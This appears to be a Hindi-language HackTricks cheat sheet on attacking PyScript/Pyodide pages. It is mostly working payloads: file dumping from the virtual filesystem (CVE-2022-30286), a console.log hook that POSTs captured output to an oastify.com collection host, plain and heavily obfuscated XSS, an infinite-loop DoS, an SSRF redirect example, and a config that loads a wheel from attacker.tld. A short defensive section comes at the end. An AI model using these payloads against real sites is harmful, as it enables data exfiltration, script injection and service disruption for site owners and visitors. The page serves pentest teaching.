# Pyscript

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="pyscript-pentesting-गाइड"></span><span class="translation-source-anchor" id="pyscript-pentesting-guide"></span>PyScript पेनटेस्टिंग गाइड

PyScript HTML में Python को एकीकृत करने के लिए विकसित किया गया एक नया फ़्रेमवर्क है, इसलिए इसे HTML के साथ इस्तेमाल किया जा सकता है। इस चीट शीट में, आपको पता चलेगा कि अपने पेनिट्रेशन टेस्टिंग के उद्देश्यों के लिए PyScript का इस्तेमाल कैसे करें।

### <span class="translation-source-anchor" id="emscripten-virtual-memory-filesystem-से-files-dumping--retrieving"></span><span class="translation-source-anchor" id="dumping--retrieving-files-from-the-emscripten-virtual-memory-filesystem"></span>Emscripten वर्चुअल मेमोरी फ़ाइलसिस्टम से फ़ाइलें डंप करना / प्राप्त करना:

`CVE ID: CVE-2022-30286`.<sup>[[3]](#references)[[7]](#references)</sup>\
\
कोड:

```html
<py-script>
  with open('/lib/python3.10/site-packages/_pyodide/_base.py', 'r') as fin: out
  = fin.read() print(out)
</py-script>
```

परिणाम:

![PyScript पेंटेस्टिंग गाइड - Emscripten वर्चुअल मेमोरी फ़ाइल सिस्टम से फ़ाइलें डंप करना / पुनः प्राप्त करना: = fin.read() print(out)](https://user-images.githubusercontent.com/66295316/166847974-978c4e23-05fa-402f-884a-38d91329bac3.png)

### <span class="translation-source-anchor" id="emscripten-virtual-memory-filesystem-का-oob-data-exfiltration-console-monitoring"></span><span class="translation-source-anchor" id="oob-data-exfiltration-of-the-emscripten-virtual-memory-filesystem-console-monitoring"></span>[Emscripten वर्चुअल मेमोरी फ़ाइल सिस्टम से OOB डेटा एक्सफ़िल्ट्रेशन (कंसोल मॉनिटरिंग)](https://github.com/s/jcd3T19P0M8QRnU1KRDk/~/changes/Wn2j4r8jnHsV8mBiqPk5/blogs/the-art-of-vulnerability-chaining-pyscript)

`CVE ID: CVE-2022-30286`.<sup>[[3]](#references)[[7]](#references)</sup>\
\
कोड:

```html
<py-script>
  x = "CyberGuy" if x == "CyberGuy": with
  open('/lib/python3.10/asyncio/tasks.py') as output: contents = output.read()
  print(contents) print('
  <script>
    console.pylog = console.log
    console.logs = []
    console.log = function () {
      console.logs.push(Array.from(arguments))
      console.pylog.apply(console, arguments)
      fetch("http://9hrr8wowgvdxvlel2gtmqbspigo8cx.oastify.com/", {
        method: "POST",
        headers: { "Content-Type": "text/plain;charset=utf-8" },
        body: JSON.stringify({ content: btoa(console.logs) }),
      })
    }
  </script>
  ')
</py-script>
```

परिणाम:

![Emscripten वर्चुअल मेमोरी फ़ाइल सिस्टम से फ़ाइलें डंप करना / पुनर्प्राप्त करना - Emscripten वर्चुअल मेमोरी फ़ाइल सिस्टम का OOB डेटा एक्सफिल्ट्रेशन (कंसोल मॉनिटरिंग): क्रॉस-साइट स्क्रिप्टिंग...](https://user-images.githubusercontent.com/66295316/166848198-49f71ccb-73cf-476b-b8f3-139e6371c432.png)

### <span class="translation-source-anchor" id="cross-site-scripting-सामानय"></span><span class="translation-source-anchor" id="cross-site-scripting-ordinary"></span>क्रॉस-साइट स्क्रिप्टिंग (साधारण)

कोड:

```python
<py-script>
        print("<img src=x onerror='alert(document.domain)'>")
</py-script>
```

परिणाम:

![Emscripten वर्चुअल मेमोरी फ़ाइल सिस्टम का OOB डेटा निष्कासन (कंसोल मॉनिटरिंग) - क्रॉस-साइट स्क्रिप्टिंग (सामान्य): क्रॉस-साइट स्क्रिप्टिंग (अस्पष्टित Python)](https://user-images.githubusercontent.com/66295316/166848393-e835cf6b-992e-4429-ad66-bc54b98de5cf.png)

### <span class="translation-source-anchor" id="cross-site-scripting-python-obfuscated"></span>क्रॉस-साइट स्क्रिप्टिंग (अस्पष्टित Python)

कोड:

```python
<py-script>
sur = "\u0027al";fur = "e";rt = "rt"
p = "\x22x$$\x22\x29\u0027\x3E"
s = "\x28";pic = "\x3Cim";pa = "g";so = "sr"
e = "c\u003d";q = "x"
y = "o";m = "ner";z = "ror\u003d"

print(pic+pa+" "+so+e+q+" "+y+m+z+sur+fur+rt+s+p)
</py-script>
```

परिणाम:

![क्रॉस साइट स्क्रिप्टिंग (सामान्य) - क्रॉस साइट स्क्रिप्टिंग (Python ऑबफस्केटेड): print(pic+pa+" "+so+e+q+" "+y+m+z+sur+fur+rt+s+p)](https://user-images.githubusercontent.com/66295316/166848370-d981c94a-ee05-42a8-afb8-ccc4fc9f97a0.png)

### <span class="translation-source-anchor" id="cross-site-scripting-javascript-obfuscation"></span>क्रॉस साइट स्क्रिप्टिंग (JavaScript ऑबफस्केशन)

कोड:

```html
<py-script>
  prinht(""
  <script>
    var _0x3675bf = _0x5cf5
    function _0x5cf5(_0xced4e9, _0x1ae724) {
      var _0x599cad = _0x599c()
      return (
        (_0x5cf5 = function (_0x5cf5d2, _0x6f919d) {
          _0x5cf5d2 = _0x5cf5d2 - 0x94
          var _0x14caa7 = _0x599cad[_0x5cf5d2]
          return _0x14caa7
        }),
        _0x5cf5(_0xced4e9, _0x1ae724)
      )
    }
    ;(function (_0x5ad362, _0x98a567) {
      var _0x459bc5 = _0x5cf5,
        _0x454121 = _0x5ad362()
      while (!![]) {
        try {
          var _0x168170 =
            (-parseInt(_0x459bc5(0x9e)) / 0x1) *
              (parseInt(_0x459bc5(0x95)) / 0x2) +
            (parseInt(_0x459bc5(0x97)) / 0x3) *
              (-parseInt(_0x459bc5(0x9c)) / 0x4) +
            -parseInt(_0x459bc5(0x99)) / 0x5 +
            (-parseInt(_0x459bc5(0x9f)) / 0x6) *
              (parseInt(_0x459bc5(0x9d)) / 0x7) +
            (-parseInt(_0x459bc5(0x9b)) / 0x8) *
              (-parseInt(_0x459bc5(0x9a)) / 0x9) +
            -parseInt(_0x459bc5(0x94)) / 0xa +
            (parseInt(_0x459bc5(0x98)) / 0xb) *
              (parseInt(_0x459bc5(0x96)) / 0xc)
          if (_0x168170 === _0x98a567) break
          else _0x454121["push"](_0x454121["shift"]())
        } catch (_0x5baa73) {
          _0x454121["push"](_0x454121["shift"]())
        }
      }
    })(_0x599c, 0x28895),
      prompt(document[_0x3675bf(0xa0)])
    function _0x599c() {
      var _0x34a15f = [
        "15170376Sgmhnu",
        "589203pPKatg",
        "11BaafMZ",
        "445905MAsUXq",
        "432bhVZQo",
        "14792bfmdlY",
        "4FKyEje",
        "92890jvCozd",
        "36031bizdfX",
        "114QrRNWp",
        "domain",
        "3249220MUVofX",
        "18cpppdr",
      ]
      _0x599c = function () {
        return _0x34a15f
      }
      return _0x599c()
    }
  </script>
  "")
</py-script>
```

परिणाम:

![क्रॉस-साइट स्क्रिप्टिंग (Python Obfuscated) - क्रॉस-साइट स्क्रिप्टिंग (JavaScript Obfuscation): DoS हमला (अनंत लूप)](https://user-images.githubusercontent.com/66295316/166848442-2aece7aa-47b5-4ee7-8d1d-0bf981ba57b8.png)

### <span class="translation-source-anchor" id="dos-attack-अनंत-लूप"></span><span class="translation-source-anchor" id="dos-attack-infinity-loop"></span>DoS हमला (अनंत लूप)

कोड:

```html
<py-script>
  while True:
  print("&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;")
</py-script>
```

परिणाम:

![क्रॉस-साइट स्क्रिप्टिंग (JavaScript का अस्पष्टीकरण) - DoS हमला (अनंत लूप):...](https://user-images.githubusercontent.com/66295316/166848534-3e76b233-a95d-4cab-bb2c-42dbd764fefa.png)

---

## <span class="translation-source-anchor" id="नई-vulnerabilities-और-techniques-2023-2025"></span><span class="translation-source-anchor" id="new-vulnerabilities--techniques-2023-2025"></span>नई कमजोरियाँ और तकनीकें (2023-2025)

### <span class="translation-source-anchor" id="अनियंतरित-redirects-के-माधयम-से-server-side-request-forgery-cve-2025-50182"></span><span class="translation-source-anchor" id="server-side-request-forgery-via-uncontrolled-redirects-cve-2025-50182"></span>अनियंत्रित रीडायरेक्ट के माध्यम से सर्वर-साइड रिक्वेस्ट फोर्जरी (CVE-2025-50182)

`urllib3 >= 2.2.0, < 2.5.0` Pyodide के ब्राउज़र ट्रांसपोर्ट के साथ इस्तेमाल किए जाने पर रिक्वेस्ट पैरामीटर `redirect` और `retries` को अनदेखा करता है। यदि कोई हमलावर लक्षित URL को प्रभावित कर सकता है, तो कोड क्रॉस-डोमेन रीडायरेक्ट का अनुसरण कर सकता है, भले ही उसे urllib3 से इन्हें अक्षम करने के लिए कहा गया हो, जिससे SSRF सुरक्षा कमज़ोर पड़ती है।<sup>[[1]](#references)[[4]](#references)</sup>

```html
<script type="py">
import urllib3
http = urllib3.PoolManager()
r = http.request(
    "GET",
    "https://evil.example/302",
    retries=False,
    redirect=False,
)  # ignored by affected Pyodide/browser runtimes
print(r.status, r.url)
</script>
```

Node.js के लिए `urllib3 >= 2.5.0` पर अपग्रेड करें, लेकिन ब्राउज़र में redirects को अक्षम करने के लिए urllib3 पर निर्भर न रहें; इसके बजाय अनुरोध करने से पहले destinations को validate करें या allow-list में शामिल करें।<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="arbitrary-package-loading-और-supply-chain-attacks"></span><span class="translation-source-anchor" id="arbitrary-package-loading--supply-chain-attacks"></span>मनमाने package लोड करना और supply-chain हमले

PyScript का Pyodide configuration `packages` में मनमाने wheel URLs स्वीकार करता है; यदि कोई हमलावर उस configuration को संशोधित कर सकता है या उसमें कुछ इंजेक्ट कर सकता है, तो उसके बाद किया गया import पीड़ित के ब्राउज़र में हमलावर-नियंत्रित Python कोड चला सकता है।<sup>[[5]](#references)[[6]](#references)</sup>

```html
<py-config>
packages = ["https://attacker.tld/payload-0.0.1-py3-none-any.whl"]
</py-config>
<script type="py">
import payload  # executes attacker-controlled code at import
</script>
```

Pyodide पैकेज का WebAssembly build किए बिना मनमाने URLs से pure-Python wheels इंस्टॉल कर सकता है।<sup>[[6]](#references)</sup> इस कॉन्फ़िगरेशन को developer के नियंत्रण में रखें, पैकेज के सटीक नामों या URLs की allow-list बनाएँ, और build या deployment के दौरान remote wheel digests सत्यापित करें।

### <span class="translation-source-anchor" id="output-sanitisation-changes-2023"></span>आउटपुट sanitisation में बदलाव (2023+)

* legacy उदाहरणों में इस्तेमाल किए गए 2022.05.1 implementation में, `print()` बिना HTML escaping के `text/plain` आउटपुट लिखता है, इसलिए इसमें XSS का जोखिम है।<sup>[[8]](#references)</sup>
* वर्तमान `display()` helper plain strings के लिए डिफ़ॉल्ट रूप से **HTML को escape करता है**; raw markup को `pyscript.HTML()` में लपेटना होगा।<sup>[[2]](#references)</sup>

```python
from pyscript import display, HTML

display("<b>escaped</b>")          # renders literally

display(HTML("<b>not-escaped</b>")) # executes as HTML -> potential XSS if untrusted
```

अविश्वसनीय इनपुट के लिए `display()` का उपयोग करें और अविश्वसनीय स्ट्रिंग्स को `HTML()` में न दें।<sup>[[2]](#references)</sup>

---

## <span class="translation-source-anchor" id="defensive-best-practices"></span>रक्षात्मक सर्वोत्तम अभ्यास

* **पैकेजों को अद्यतित रखें** – Node.js में `urllib3 >= 2.5.0` का उपयोग करें और ब्राउज़र रीडायरेक्ट संबंधी मान्यताओं की अलग से समीक्षा करें।<sup>[[4]](#references)</sup>
* **पैकेज स्रोतों को सीमित करें** – PyPI नामों या सटीक विश्वसनीय URLs को अनुमति-सूची में रखें, और बिल्ड या परिनियोजन के दौरान दूरस्थ wheel डाइजेस्ट सत्यापित करें।<sup>[[5]](#references)[[6]](#references)</sup>
* **Content Security Policy को सुदृढ़ करें** – इनलाइन JavaScript को अस्वीकृत करें (`script-src 'self' 'sha256-…'`), ताकि इंजेक्ट किए गए `<script>` ब्लॉक निष्पादित न हो सकें।
* **उपयोगकर्ता द्वारा दिए गए `<py-script>` / `<script type="py">` टैग अस्वीकृत करें** – HTML को अन्य उपयोगकर्ताओं को वापस दिखाने से पहले सर्वर पर सैनिटाइज़ करें।
* **वर्कर्स को अलग-थलग रखें** – यदि आपको वर्कर्स से DOM तक सिंक्रोनस पहुँच की आवश्यकता नहीं है, तो `SharedArrayBuffer` और उससे जुड़ी CORS हेडर आवश्यकताओं से बचने के लिए `sync_main_only` फ़्लैग सक्षम करें।<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [NVD – CVE-2025-50182](https://nvd.nist.gov/vuln/detail/CVE-2025-50182)
- [2] [PyScript अंतर्निहित सुविधाओं का दस्तावेज़ीकरण – `display` और `HTML`](https://docs.pyscript.net/2024.6.1/user-guide/builtins/)
- [3] [Cyber Guy - कमज़ोरियों की चेनिंग की कला (PyScript)](https://cyber-guy.gitbook.io/cyber-guy/blogs/the-art-of-vulnerability-chaining-pyscript)
- [4] [urllib3 सुरक्षा सलाह – CVE-2025-50182](https://github.com/urllib3/urllib3/security/advisories/GHSA-48p4-8xcf-vxj5)
- [5] [PyScript कॉन्फ़िगरेशन दस्तावेज़ीकरण – पैकेज और `sync_main_only`](https://docs.pyscript.net/2026.7.3/user-guide/configuration/)
- [6] [Pyodide – पैकेज लोड करना](https://pyodide.org/en/stable/usage/loading-packages.html)
- [7] [NVD – CVE-2022-30286](https://nvd.nist.gov/vuln/detail/CVE-2022-30286)
- [8] [PyScript 2022.05.1 `pyscript.py` कार्यान्वयन](https://github.com/pyscript/pyscript/blob/2022.05.1/pyscriptjs/src/pyscript.py)

{{#include ../../banners/hacktricks-training.md}}
